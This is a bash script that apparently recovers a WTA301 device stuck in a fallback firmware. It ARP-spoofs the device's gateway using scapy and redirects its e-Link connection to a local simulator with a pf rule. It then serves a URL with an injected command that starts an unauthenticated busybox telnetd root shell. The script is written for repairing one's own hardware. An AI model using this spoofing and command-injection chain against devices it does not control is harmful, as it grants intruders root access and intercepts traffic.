#!/bin/bash
# macOS-local e-Link bootstrap for a WTA301 that dropped to the 2.0.2 fallback
# system (SSH 22 down, telnet 23 / web 80 up) because its overlay UBIFS broke.
#
# Runs ENTIRELY on the Mac: no router configuration, no broadcast ARP, no ARP
# poisoning of other devices.  It only sends unicast ARP replies to --target so
# that target's gateway entry temporarily points to this Mac, adds a local pf
# rdr for target:32768 -> this Mac's e-Link simulator, and enables IP forwarding
# so target's other traffic still reaches the real gateway through the Mac.
# When target's SSH 22 comes back (or on Ctrl-C / timeout) it restores target's
# gateway ARP entry, pf and forwarding, and stops the helpers.
#
# Requires: sudo (for BPF ARP, pfctl, sysctl), Python 3 + scapy, lsof, ping, arp.
# The e-Link simulator is tools/elink_srv.py in this repository.
#
# Usage:
#   sudo bash tools/mac_elink_bootstrap.sh --target 10.89.2.253 [--iface en0]
#
# While it runs, from another terminal:
#   nc -z <target> 2323     # wait for the temporary root shell
#   then run tools/repair_overlay_ubi.sh on the device (see docs/24)
#
# NEVER use this while any production traffic depends on the target's routing;
# only for your own devices.  Stop with Ctrl-C at any time to restore.
set -u

IFACE=en0
TARGET=""
ELINK_PORT=32768
TELNET_PORT=2323
HTTP_PORT=8099
DURATION=1800
ELINK_SRV="$(cd "$(dirname "$0")" 2>/dev/null && pwd)/elink_srv.py"

usage() {
	cat <<EOF
Usage: sudo bash $0 --target <ip> [options]
  --target IP      device stuck in 2.0.2 fallback (required)
  --iface IFACE    macOS interface (default en0)
  --port N         e-Link port the device connects to (default 32768)
  --telnet-port N  temporary telnetd port (default 2323)
  --http-port N    local HTTP port for the appd URL payload (default 8099)
  --duration N     max seconds before auto-cleanup (default 1800)
  --elink-srv PATH path to elink_srv.py (default alongside this script)
EOF
}

while [ $# -gt 0 ]; do
	case "$1" in
		--target) TARGET=${2:-}; shift 2 ;;
		--iface) IFACE=${2:-}; shift 2 ;;
		--port) ELINK_PORT=${2:-}; shift 2 ;;
		--telnet-port) TELNET_PORT=${2:-}; shift 2 ;;
		--http-port) HTTP_PORT=${2:-}; shift 2 ;;
		--duration) DURATION=${2:-}; shift 2 ;;
		--elink-srv) ELINK_SRV=${2:-}; shift 2 ;;
		-h|--help) usage; exit 0 ;;
		*) echo "unknown argument: $1"; usage; exit 1 ;;
	esac
done

[ -n "${TARGET}" ] || { usage; exit 1; }
[ "$(id -u)" = 0 ] || { echo "请用 sudo 运行: sudo bash $0 --target $TARGET"; exit 1; }
[ -f "${ELINK_SRV}" ] || { echo "找不到 ${ELINK_SRV}"; exit 1; }

norm_mac() {
	python3 -c 'import sys,re
s=":".join(x.zfill(2) for x in sys.argv[1].split(":"))
if not re.fullmatch(r"([0-9a-f]{2}:){5}[0-9a-f]{2}", s): sys.exit(1)
print(s)' "$1"
}

MAC_IP=$(ipconfig getifaddr "${IFACE}" 2>/dev/null || true)
if [ -z "${MAC_IP}" ]; then
	MAC_IP=$(ifconfig "${IFACE}" 2>/dev/null | awk '/inet /{print $2; exit}')
fi
[ -n "${MAC_IP}" ] || { echo "接口 ${IFACE} 没有 IPv4 地址"; exit 1; }
MAC_MAC_RAW=$(ifconfig "${IFACE}" 2>/dev/null | awk '/ether /{print $2; exit}')
[ -n "${MAC_MAC_RAW}" ] || { echo "无法读取 ${IFACE} 的 MAC"; exit 1; }
MAC_MAC=$(norm_mac "${MAC_MAC_RAW}") || { echo "无法解析 ${IFACE} 的 MAC: ${MAC_MAC_RAW}"; exit 1; }

GW=$(route -n get default 2>/dev/null | awk '/gateway:/{print $2; exit}')
[ -n "${GW}" ] || { echo "没有默认网关"; exit 1; }
ping -c 1 -t 2 "${GW}" >/dev/null 2>&1 || true
REAL_GW_MAC_RAW=$(arp -n "${GW}" | awk '/ at /{for(i=1;i<=NF;i++) if($i=="at"){print $(i+1); exit}}')
[ -n "${REAL_GW_MAC_RAW}" ] || { echo "无法获取网关 ${GW} 的 MAC（先 ping 一次网关）"; exit 1; }
REAL_GW_MAC=$(norm_mac "${REAL_GW_MAC_RAW}") || { echo "无法解析网关 MAC: ${REAL_GW_MAC_RAW}"; exit 1; }

ping -c 1 -t 2 "${TARGET}" >/dev/null 2>&1 || true
TARGET_MAC_RAW=$(arp -n "${TARGET}" | awk '/ at /{for(i=1;i<=NF;i++) if($i=="at"){print $(i+1); exit}}')
[ -n "${TARGET_MAC_RAW}" ] || { echo "无法获取目标 ${TARGET} 的 MAC（确认目标在线且同网段）"; exit 1; }
TARGET_MAC=$(norm_mac "${TARGET_MAC_RAW}") || { echo "无法解析目标 MAC: ${TARGET_MAC_RAW}"; exit 1; }

if [ "${TARGET}" = "${MAC_IP}" ]; then echo "target 不能是本机"; exit 1; fi

TMPD=$(mktemp -d /tmp/wta301-elink.XXXXXX)
LOGF="${TMPD}/elink_srv.log"
STOP="${TMPD}/arp.stop"
ARPPY="${TMPD}/arp.py"
PF_CONF="${TMPD}/pf.conf"
PF_BEFORE="${TMPD}/pf.before"
HTTPDIR="${TMPD}/http"
mkdir -p "${HTTPDIR}"
printf 'x' > "${HTTPDIR}/x"
: > "${LOGF}"

echo "[*] target=${TARGET} mac=${TARGET_MAC}"
echo "[*] 本机=${MAC_IP}/${MAC_MAC} iface=${IFACE} gw=${GW} (${REAL_GW_MAC})"
echo "[*] 只向目标单播 ARP 应答；不广播、不改任何路由器配置；结束时自动恢复。"
echo "[*] 临时目录: ${TMPD}"

ELINKPID=""; ARPPID=""; HTTPPID=""; CLEANED=0
FWD_ORIG=$(sysctl -n net.inet.ip.forwarding 2>/dev/null || echo 0)
PF_WAS=0
pfctl -si 2>/dev/null | grep -q "Status: Enabled" && PF_WAS=1

restore_pf() {
	if [ -s "${PF_BEFORE}" ]; then
		pfctl -f "${PF_BEFORE}" >/dev/null 2>&1 || true
	else
		pfctl -f /etc/pf.conf >/dev/null 2>&1 || true
	fi
	if [ "${PF_WAS}" = 1 ]; then
		pfctl -E >/dev/null 2>&1 || true
	else
		pfctl -d >/dev/null 2>&1 || true
	fi
}

cleanup() {
	[ "${CLEANED}" = 1 ] && return 0
	CLEANED=1
	echo ""
	echo "[*] 清理：恢复目标的网关 ARP、还原 pf/转发、停止本地辅助进程..."
	touch "${STOP}"
	sleep 4
	kill "${ARPPID}" "${ELINKPID}" "${HTTPPID}" 2>/dev/null || true
	restore_pf
	sysctl -w net.inet.ip.forwarding="${FWD_ORIG}" >/dev/null 2>&1 || true
	# If the ARP helper already exited the stop file exists; remove temp dir.
	rm -rf "${TMPD}"
	echo "[*] 清理完成。请确认：net.inet.ip.forwarding=${FWD_ORIG}，无 ${ELINK_PORT} 监听。"
	exit 0
}
trap cleanup INT TERM EXIT

# ARP helper: unicast replies only to TARGET; restore real gateway MAC on stop.
cat > "${ARPPY}" <<'PY'
import sys, time, os
from scapy.all import ARP, Ether, sendp
iface, gw, target, macmac, targetmac, realgw, stop = sys.argv[1:8]
poison = Ether(src=macmac, dst=targetmac) / ARP(op=2, psrc=gw, pdst=target, hwsrc=macmac, hwdst=targetmac)
while not os.path.exists(stop):
    sendp(poison, iface=iface, verbose=False)
    time.sleep(1)
restore = Ether(src=macmac, dst=targetmac) / ARP(op=2, psrc=gw, pdst=target, hwsrc=realgw, hwdst=targetmac)
for _ in range(5):
    sendp(restore, iface=iface, verbose=False)
    time.sleep(0.3)
PY

# Local HTTP for the appd download URL (reuse if the port is already serving x)
if ! lsof -nP -iTCP:"${HTTP_PORT}" -sTCP:LISTEN >/dev/null 2>&1; then
	(cd "${HTTPDIR}" && nohup python3 -m http.server "${HTTP_PORT}" --bind 0.0.0.0 >"${TMPD}/http.log" 2>&1 & echo $! >"${TMPD}/http.pid")
	sleep 1
	HTTPPID=$(cat "${TMPD}/http.pid" 2>/dev/null || true)
	echo "[*] 已启动本地 HTTP ${HTTP_PORT} (pid ${HTTPPID:-?})"
else
	if curl -s -m 2 -o /dev/null "http://${MAC_IP}:${HTTP_PORT}/x"; then
		echo "[*] 复用已在运行的 HTTP ${HTTP_PORT}"
	else
		echo "端口 ${HTTP_PORT} 已被占用且不是本脚本目录；请换 --http-port 或先停止占用进程"
		exit 1
	fi
fi

# Forward other target traffic so only its :ELINK_PORT stream is intercepted.
sysctl -w net.inet.ip.forwarding=1 >/dev/null 2>&1 || true
echo "[*] ip.forwarding 原值=${FWD_ORIG}，已临时设为 1"

pfctl -sr > "${PF_BEFORE}" 2>/dev/null || true
cat > "${PF_CONF}" <<EOF
rdr pass on ${IFACE} inet proto tcp from ${TARGET} to any port ${ELINK_PORT} -> ${MAC_IP} port ${ELINK_PORT}
pass all
EOF
pfctl -f "${PF_CONF}" >/dev/null 2>&1 || { echo "ERROR: pfctl 加载规则失败"; exit 1; }
if [ "${PF_WAS}" = 0 ]; then pfctl -E >/dev/null 2>&1 || true; fi
echo "[*] pf 规则已加载：rdr ${TARGET}:${ELINK_PORT} -> ${MAC_IP}:${ELINK_PORT}（原 pf 启用状态=${PF_WAS}）"

URL="http://${MAC_IP}:${HTTP_PORT}/x;(/bin/busybox telnetd -l /bin/sh -p ${TELNET_PORT} >/dev/null 2>&1 &);"
python3 "${ARPPY}" "${IFACE}" "${GW}" "${TARGET}" "${MAC_MAC}" "${TARGET_MAC}" "${REAL_GW_MAC}" "${STOP}" &
ARPPID=$!
sleep 1
python3 "${ELINK_SRV}" --port "${ELINK_PORT}" --duration "${DURATION}" --log "${LOGF}" --url "${URL}" &
ELINKPID=$!
sleep 1
lsof -nP -iTCP:"${ELINK_PORT}" -sTCP:LISTEN | tail -n +2 || true

echo "[*] 运行中：等待目标 elinkclt 重连（约 1-10 分钟；最长 ${DURATION}s）；检测到目标 22 恢复后自动清理。"
echo "[*] 保持此终端运行；目标 ${TELNET_PORT} 开放后，在另一终端登录并执行 repair_overlay_ubi.sh；完成后设备会重启，脚本自动退出。"
START=$(date +%s); LAST=0; SAW=0
while :; do
	sleep 2
	NOW=$(date +%s)
	if [ $((NOW - START)) -ge "${DURATION}" ]; then
		echo "[*] 超时 ${DURATION}s，清理退出。"
		break
	fi
	SZ=$(wc -c < "${LOGF}" 2>/dev/null | tr -d ' ')
	if [ "${SZ:-0}" -gt "${LAST}" ]; then
		tail -c +$((LAST + 1)) "${LOGF}" 2>/dev/null | tail -n 6
		LAST=${SZ}
	fi
	if nc -z -G 1 "${TARGET}" 22 >/dev/null 2>&1; then
		echo "[*] $(date +%T) 目标 22 已开放，清理退出。"
		break
	fi
	if [ "${SAW}" = 0 ] && nc -z -G 1 "${TARGET}" "${TELNET_PORT}" >/dev/null 2>&1; then
		echo "[*] $(date +%T) 临时 telnet ${TELNET_PORT} 已开放；保持运行，修复完成后重启目标即可。"
		SAW=1
	fi
done
exit 0
